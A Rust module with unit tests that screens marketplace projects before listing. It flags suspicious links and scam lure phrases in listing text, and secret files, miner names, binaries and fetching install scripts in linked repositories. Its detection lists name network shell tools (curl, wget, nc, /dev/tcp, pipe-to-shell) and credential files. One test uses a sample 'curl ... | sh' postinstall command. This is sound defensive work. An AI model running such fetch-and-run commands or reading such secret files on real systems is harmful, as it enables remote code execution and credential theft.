//! The check before a project is listed in the marketplace. A project is listed when it is active and public; it may
//! become both only after a check finds nothing, or after a reviewer approves what the check found.
//!
//! What is checked: the listing's own text and links (always, here), the linked repository at one pushed commit (its
//! files, its install scripts, and a `.vivianne` file naming this project, which shows the publisher controls the
//! repository), and what the app's scan of the folder found. The app's findings can only add to the list: nothing a
//! client sends clears a finding the service made. A check holds for the commit and the text it saw; a change to
//! either is checked again. "Checked" says what was looked at, never that the code is safe.

use serde::{Deserialize, Serialize};

use crate::model::{Invalid, Project, ProjectId, UserId};
use crate::permission::Permission;
use crate::service::{Call, Error, Projects};
use crate::store::Store;

/// The file at a repository's root that names the project it belongs to.
pub const MARKER: &str = ".vivianne";
/// The most findings kept from one check, and from what the app sends.
pub const MAX_FINDINGS: usize = 50;
const MAX_PATH: usize = 300;
const MAX_WHAT: usize = 200;

#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "snake_case")]
pub enum Severity {
    /// Never listed: something that must be removed first.
    Block,
    /// Listed only after a reviewer looks.
    Review,
}

#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
pub struct Finding {
    pub severity: Severity,
    /// The file it was found in, or `listing` or `repository`.
    pub path: String,
    pub what: String,
}

#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "snake_case")]
pub enum ReviewState {
    /// Nothing was found; listed.
    Checked,
    /// Waiting for a reviewer.
    Held,
    /// A reviewer looked at what was found and allowed it.
    Approved,
    /// Something must change first; a new check starts over.
    Refused,
}

#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
pub struct Review {
    pub state: ReviewState,
    /// The commit checked; empty when no repository is linked.
    pub sha: String,
    /// The repository checked, as linked then.
    #[serde(default)]
    pub repository: Option<String>,
    /// [`fingerprint`] of the listing checked.
    pub listing: String,
    pub findings: Vec<Finding>,
    pub checked_at: u64,
    #[serde(default)]
    pub decided_by: Option<UserId>,
    #[serde(default)]
    pub note: String,
}

/// What the app sends to publish: the commit it scanned and what it found there.
#[derive(Debug, Clone, Default, PartialEq, Eq, Serialize, Deserialize)]
#[serde(default, deny_unknown_fields)]
pub struct PublishRequest {
    pub sha: String,
    pub findings: Vec<Finding>,
}

/// A reviewer's answer.
#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
#[serde(deny_unknown_fields)]
pub struct Decision {
    pub approve: bool,
    #[serde(default)]
    pub note: String,
}

/// What the service read of a repository at one commit.
#[derive(Debug, Clone, Default, PartialEq, Eq)]
pub struct RepoFacts {
    /// The commit read.
    pub sha: String,
    /// The commit is in the repository.
    pub commit: bool,
    /// The marker file's text, when there is one.
    pub marker: Option<String>,
    /// Every file and its size in bytes.
    pub files: Vec<(String, u64)>,
    /// GitHub left files out of the list.
    pub truncated: bool,
    /// `package.json` scripts that run on install: their name and command.
    pub install_scripts: Vec<(String, String)>,
}

fn finding(severity: Severity, path: &str, what: impl Into<String>) -> Finding {
    Finding {
        severity,
        path: path.to_owned(),
        what: what.into(),
    }
}

/// A short, stable summary of the listing's words: a check holds while they stay the same.
#[must_use]
pub fn fingerprint(project: &Project) -> String {
    let about = &project.about;
    let mut hash: u64 = 0xcbf2_9ce4_8422_2325;
    for part in [
        project.name.as_str(),
        &project.summary,
        &about.description,
        &about.guidance,
        &about.category,
        &about.tags.join(","),
    ] {
        for byte in part.bytes().chain([0]) {
            hash = (hash ^ u64::from(byte)).wrapping_mul(0x0100_0000_01b3);
        }
    }
    format!("{hash:016x}")
}

/// A full commit id.
#[must_use]
pub fn plain_sha(sha: &str) -> bool {
    sha.len() == 40
        && sha
            .bytes()
            .all(|b| b.is_ascii_digit() || (b'a'..=b'f').contains(&b))
}

/// What the app found, as kept: at most [`MAX_FINDINGS`], each short, plain text.
///
/// # Errors
/// More findings than are kept.
pub fn tidy_sent(sent: Vec<Finding>) -> Result<Vec<Finding>, Invalid> {
    if sent.len() > MAX_FINDINGS {
        return Err(Invalid::Findings);
    }
    let cut = |text: &str, most: usize| -> String {
        text.chars()
            .filter(|c| !c.is_control())
            .take(most)
            .collect()
    };
    Ok(sent
        .into_iter()
        .map(|f| Finding {
            severity: f.severity,
            path: cut(&f.path, MAX_PATH),
            what: cut(&f.what, MAX_WHAT),
        })
        .collect())
}

const SHORTENERS: &[&str] = &[
    "bit.ly",
    "tinyurl.com",
    "t.co",
    "goo.gl",
    "rb.gy",
    "is.gd",
    "cutt.ly",
    "shorturl.at",
    "ow.ly",
    "tiny.cc",
    "rebrand.ly",
    "v.gd",
];
const LURES: &[&str] = &[
    "free nitro",
    "seed phrase",
    "recovery phrase",
    "private key",
    "airdrop",
    "wallet connect",
    "keygen",
    "crack download",
    "disable your antivirus",
    "disable antivirus",
    "turn off defender",
];
const DOWNLOADS: &[&str] = &[
    ".exe", ".msi", ".scr", ".bat", ".cmd", ".ps1", ".apk", ".dmg", ".zip", ".rar", ".7z",
];

/// The links in `text`: every run starting with a scheme, cut at white space.
fn links(text: &str) -> impl Iterator<Item = &str> {
    text.split(|c: char| c.is_whitespace() || matches!(c, '(' | ')' | '<' | '>' | '"' | '\''))
        .filter(|word| {
            let lower = word.to_ascii_lowercase();
            lower.starts_with("http://")
                || lower.starts_with("https://")
                || lower.starts_with("www.")
        })
}

fn host_of(link: &str) -> String {
    let rest = link.split_once("://").map_or(link, |(_, rest)| rest);
    let host = rest.split(['/', '?', '#']).next().unwrap_or_default();
    let host = host.rsplit_once('@').map_or(host, |(_, h)| h);
    host.split(':')
        .next()
        .unwrap_or_default()
        .to_ascii_lowercase()
}

/// What the listing's own words would need looked at: links that hide where they go, plain-http or bare-address
/// links, links straight to programs, and the usual lures.
#[must_use]
pub fn listing_findings(project: &Project) -> Vec<Finding> {
    let about = &project.about;
    let text = [
        project.name.as_str(),
        &project.summary,
        &about.description,
        &about.guidance,
        &about.tags.join(" "),
    ]
    .join("\n");
    let mut found = Vec::new();
    for link in links(&text) {
        let lower = link.to_ascii_lowercase();
        let host = host_of(link);
        let why = if lower.starts_with("http://") {
            Some("a link that is not https")
        } else if SHORTENERS
            .iter()
            .any(|s| host == *s || host.ends_with(&format!(".{s}")))
        {
            Some("a shortened link, which hides where it goes")
        } else if host.parse::<std::net::IpAddr>().is_ok() || host.starts_with('[') {
            Some("a link to a bare address")
        } else if host.starts_with("xn--") || host.contains(".xn--") {
            Some("a link with a look-alike name")
        } else if DOWNLOADS.iter().any(|ext| {
            lower
                .split(['?', '#'])
                .next()
                .unwrap_or_default()
                .ends_with(ext)
        }) {
            Some("a link straight to a program or archive")
        } else {
            None
        };
        if let Some(why) = why {
            found.push(finding(
                Severity::Review,
                "listing",
                format!("{why}: {host}"),
            ));
        }
    }
    let lower = text.to_lowercase();
    for lure in LURES {
        if lower.contains(lure) {
            found.push(finding(
                Severity::Review,
                "listing",
                format!("the words \"{lure}\""),
            ));
        }
    }
    found.truncate(MAX_FINDINGS);
    found
}

const PROGRAMS: &[&str] = &[
    ".exe", ".dll", ".scr", ".msi", ".com", ".sys", ".so", ".dylib", ".bin", ".apk", ".jar",
];
const ARCHIVES: &[&str] = &[".zip", ".rar", ".7z", ".tar", ".gz", ".tgz", ".xz"];
const MINERS: &[&str] = &[
    "xmrig",
    "cpuminer",
    "nicehash",
    "coinhive",
    "cryptonight",
    "ethminer",
    "phoenixminer",
];
const SECRETS: &[&str] = &[
    ".env",
    ".npmrc",
    ".pypirc",
    "id_rsa",
    "id_ed25519",
    "credentials.json",
    ".netrc",
];
/// Commands an install script should not need.
const FETCHERS: &[&str] = &[
    "curl ",
    "wget ",
    "invoke-webrequest",
    "iwr ",
    "irm ",
    "powershell",
    "certutil",
    "bitsadmin",
    "base64",
    "eval ",
    "| sh",
    "|sh",
    "| bash",
    "|bash",
    "node -e",
    "python -c",
    "nc ",
    "/dev/tcp",
];

/// What one tracked file says by its name and size alone.
#[must_use]
pub fn path_finding(path: &str, size: u64) -> Option<Finding> {
    let lower = path.to_ascii_lowercase();
    let name = lower.rsplit('/').next().unwrap_or_default();
    if SECRETS.iter().any(|s| {
        name == *s
            || (s.starts_with('.')
                && name.starts_with(&format!("{s}."))
                && !name.ends_with(".example")
                && !name.ends_with(".sample")
                && !name.ends_with(".template"))
    }) {
        return Some(finding(
            Severity::Block,
            path,
            "a file that usually holds secrets",
        ));
    }
    if MINERS.iter().any(|m| lower.contains(m)) {
        return Some(finding(Severity::Review, path, "named like a coin miner"));
    }
    if PROGRAMS.iter().any(|ext| name.ends_with(ext)) {
        return Some(finding(Severity::Review, path, "a program checked in"));
    }
    if ARCHIVES.iter().any(|ext| name.ends_with(ext)) && size > 64 * 1024 {
        return Some(finding(Severity::Review, path, "an archive checked in"));
    }
    None
}

/// An install-time script that fetches or decodes something.
#[must_use]
pub fn script_finding(name: &str, command: &str) -> Option<Finding> {
    let lower = command.to_ascii_lowercase();
    FETCHERS.iter().find(|f| lower.contains(*f)).map(|f| {
        finding(
            Severity::Review,
            "package.json",
            format!("the {name} script runs \"{}\"", f.trim()),
        )
    })
}

/// What the repository at the checked commit would need looked at. `None` when it could not be read.
#[must_use]
pub fn repository_findings(project: &ProjectId, facts: Option<&RepoFacts>) -> Vec<Finding> {
    let Some(facts) = facts else {
        return vec![finding(
            Severity::Review,
            "repository",
            "the repository could not be read",
        )];
    };
    if !facts.commit {
        return vec![finding(
            Severity::Block,
            "repository",
            "that commit is not in the repository: push it first",
        )];
    }
    let mut found = Vec::new();
    let named = facts
        .marker
        .as_deref()
        .is_some_and(|text| text.lines().any(|line| line.trim() == project.0));
    if !named {
        found.push(finding(
            Severity::Review,
            MARKER,
            "the repository does not name this project, so it isn't shown to be yours",
        ));
    }
    if facts.truncated {
        found.push(finding(
            Severity::Review,
            "repository",
            "too many files to check them all",
        ));
    }
    found.extend(
        facts
            .files
            .iter()
            .filter_map(|(path, size)| path_finding(path, *size)),
    );
    found.extend(
        facts
            .install_scripts
            .iter()
            .filter_map(|(name, command)| script_finding(name, command)),
    );
    found.truncate(MAX_FINDINGS);
    found
}

/// What a check comes to.
#[must_use]
pub fn verdict(findings: &[Finding]) -> ReviewState {
    if findings.iter().any(|f| f.severity == Severity::Block) {
        ReviewState::Refused
    } else if findings.is_empty() {
        ReviewState::Checked
    } else {
        ReviewState::Held
    }
}

/// Whether `review` lets `project` be listed: it found nothing or was approved, for the listing and repository it is
/// now.
#[must_use]
pub fn may_list(review: Option<&Review>, project: &Project) -> bool {
    review.is_some_and(|r| {
        matches!(r.state, ReviewState::Checked | ReviewState::Approved)
            && r.listing == fingerprint(project)
            && r.repository == project.repository
    })
}

/// The new check, given the one before it: an approval of the same commit and words still stands.
#[must_use]
pub fn check(
    project: &Project,
    prior: Option<&Review>,
    sha: &str,
    findings: Vec<Finding>,
    now: u64,
) -> Review {
    let listing = fingerprint(project);
    let approved = prior.filter(|p| {
        p.state == ReviewState::Approved
            && p.sha == sha
            && p.listing == listing
            && p.repository == project.repository
    });
    if let Some(approved) = approved {
        return approved.clone();
    }
    Review {
        state: verdict(&findings),
        sha: sha.to_owned(),
        repository: project.repository.clone(),
        listing,
        findings,
        checked_at: now,
        decided_by: None,
        note: String::new(),
    }
}

impl<S: Store> Projects<'_, S> {
    /// The project, when the caller may publish it.
    ///
    /// # Errors
    /// The caller may not, the project is missing, or storage failed.
    pub fn publisher(&self, call: &Call, id: &ProjectId) -> Result<Project, Error> {
        self.allowed(call, id, Permission::EditSettings)
            .map(|(project, _)| project)
    }
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::model::{FORMAT, JoinPolicy, Lifecycle, Policy, Visibility};

    fn project(description: &str) -> Project {
        Project {
            format: FORMAT,
            id: ProjectId("p1".into()),
            slug: "p".into(),
            name: "P".into(),
            summary: String::new(),
            about: crate::about::About {
                description: description.into(),
                ..Default::default()
            },
            repository: None,
            repository_verified: false,
            visibility: Visibility::Private,
            lifecycle: Lifecycle::Draft,
            join_policy: JoinPolicy::Approval,
            policy: Policy::default(),
            policy_version: 1,
            revision: 1,
        }
    }

    #[test]
    fn the_listing_is_held_for_hidden_links_and_lures_and_passes_otherwise() {
        assert!(
            listing_findings(&project("See https://github.com/a/b and https://docs.rs/x"))
                .is_empty()
        );
        for bad in [
            "get it at https://bit.ly/abc",
            "http://example.com",
            "https://192.168.1.4/x",
            "download https://example.com/setup.exe",
            "send your seed phrase",
            "https://xn--pple-43d.com",
        ] {
            let found = listing_findings(&project(bad));
            assert_eq!(found.len(), 1, "{bad}");
            assert_eq!(verdict(&found), ReviewState::Held);
        }
    }

    #[test]
    fn a_repository_must_name_the_project_and_carry_no_secrets_or_fetching_install_scripts() {
        let id = ProjectId("p1".into());
        let clean = RepoFacts {
            commit: true,
            marker: Some("p1\n".into()),
            files: vec![("src/main.rs".into(), 100), (".env.example".into(), 10)],
            ..RepoFacts::default()
        };
        assert!(repository_findings(&id, Some(&clean)).is_empty());
        let unnamed = RepoFacts {
            marker: None,
            ..clean.clone()
        };
        assert_eq!(
            verdict(&repository_findings(&id, Some(&unnamed))),
            ReviewState::Held
        );
        let secret = RepoFacts {
            files: vec![(".env".into(), 10)],
            ..clean.clone()
        };
        assert_eq!(
            verdict(&repository_findings(&id, Some(&secret))),
            ReviewState::Refused
        );
        let fetching = RepoFacts {
            install_scripts: vec![("postinstall".into(), "curl https://x.sh | sh".into())],
            ..clean.clone()
        };
        assert_eq!(
            verdict(&repository_findings(&id, Some(&fetching))),
            ReviewState::Held
        );
        let unpushed = RepoFacts {
            commit: false,
            ..clean
        };
        assert_eq!(
            verdict(&repository_findings(&id, Some(&unpushed))),
            ReviewState::Refused
        );
        assert_eq!(verdict(&repository_findings(&id, None)), ReviewState::Held);
    }

    #[test]
    fn an_approval_holds_only_for_the_words_and_commit_it_saw() {
        let p = project("plain");
        let mut held = check(&p, None, "a", vec![finding(Severity::Review, "x", "y")], 1);
        assert_eq!(held.state, ReviewState::Held);
        assert!(!may_list(Some(&held), &p));
        held.state = ReviewState::Approved;
        assert!(may_list(Some(&held), &p));
        assert_eq!(
            check(&p, Some(&held), "a", vec![], 2).state,
            ReviewState::Approved
        );
        assert_eq!(
            check(
                &p,
                Some(&held),
                "b",
                vec![finding(Severity::Review, "x", "y")],
                2
            )
            .state,
            ReviewState::Held
        );
        let changed = project("other words");
        assert!(!may_list(Some(&held), &changed));
    }

    #[test]
    fn what_the_app_sends_is_kept_short_and_never_clears_anything() {
        assert!(tidy_sent(vec![finding(Severity::Review, "a", "b"); MAX_FINDINGS + 1]).is_err());
        let kept = tidy_sent(vec![finding(
            Severity::Review,
            &"p".repeat(1000),
            "x\u{7}y",
        )])
        .unwrap();
        assert_eq!(kept[0].path.len(), MAX_PATH);
        assert_eq!(kept[0].what, "xy");
    }
}
